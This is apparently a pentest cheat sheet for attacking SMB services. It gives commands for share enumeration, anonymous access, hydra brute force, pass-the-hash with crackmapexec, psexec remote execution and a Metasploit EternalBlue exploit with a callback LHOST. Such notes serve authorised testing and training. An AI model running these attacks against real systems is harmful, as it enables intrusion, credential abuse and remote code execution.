# SMB / microsoft-ds (139/445)

Server Message Block — Windows file sharing. Often vulnerable to anonymous login, SMB relay and NTLM hash abuse.

## Enumerate
```bash
nmap -p445 --script smb-os-discovery <ip>     # detect OS
smbclient -L //<ip> --no-pass                 # list shares (guest/anon)
smbmap -H <ip>                                # share permissions
enum4linux -a <ip>                            # full SMB enum
```

## Access shares
```bash
smbclient //<ip>/<share> --no-pass
ls
get <file>
put <file>
```

## Brute force
```bash
hydra -L users.txt -P passwords.txt <ip> smb
```

## Known-vuln checks
```bash
nmap -p445 --script smb-vuln-ms17-010 <ip>    # EternalBlue
```

## With credentials / hashes
```bash
# Pass-the-Hash
crackmapexec smb <ip> -u Administrator -H <NTLM-Hash>
# Remote execution
psexec.py Administrator@<ip>
```

## Metasploit (EternalBlue)
```
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS <ip>
set LHOST <your-ip>
run
```

## Related
- [[../00-initial-enumeration]]
- [[../02-privesc-checklist]]
